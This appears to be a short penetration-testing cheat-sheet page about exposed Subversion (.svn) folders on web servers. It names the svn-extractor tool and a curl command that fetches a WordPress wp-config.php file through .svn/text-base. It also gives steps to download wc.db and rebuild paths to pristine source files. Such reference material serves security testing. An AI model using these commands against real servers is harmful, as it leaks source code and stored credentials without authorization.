# Subversion

> Subversion(약칭 SVN)은 소프트웨어 개발 업계에서 널리 쓰이는 중앙 집중식 버전 관리 시스템(VCS)입니다. 2000년에 CollabNet Inc.가 CVS (Concurrent Versions System)를 개선하기 위해 개발했으며, 이후 견고성과 신뢰성을 인정받아 널리 보급되었습니다.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
* [References](#references)

## Tools

* [anantshri/svn-extractor](https://github.com/anantshri/svn-extractor) - Simple script to extract all web resources by means of .SVN folder exposed over network.

    ```powershell
    python svn-extractor.py --url "url with .svn available"
    ```

## Methodology

```powershell
curl http://blog.domain.com/.svn/text-base/wp-config.php.svn-base
```

1. Download the svn database from `http://server/path_to_vulnerable_site/.svn/wc.db`

    ```powershell
    INSERT INTO "NODES" VALUES(1,'trunk/test.txt',0,'trunk',1,'trunk/test.txt',2,'normal',NULL,NULL,'file',X'2829',NULL,'$sha1$945a60e68acc693fcb74abadb588aac1a9135f62',NULL,2,1456056344886288,'bl4de',38,1456056261000000,NULL,NULL);
    ```

2. Download interesting files
    * remove `$sha1$` prefix
    * add `.svn-base` postfix
    * use first byte from hash as a subdirectory of the `pristine/` directory (`94` in this case)
    * create complete path, which will be: `http://server/path_to_vulnerable_site/.svn/pristine/94/945a60e68acc693fcb74abadb588aac1a9135f62.svn-base`

## References

* [SVN Extractor for Web Pentesters - Anant Shrivastava - March 26, 2013](https://web.archive.org/web/20130329022536/http://blog.anantshri.info:80/svn-extractor-for-web-pentesters)
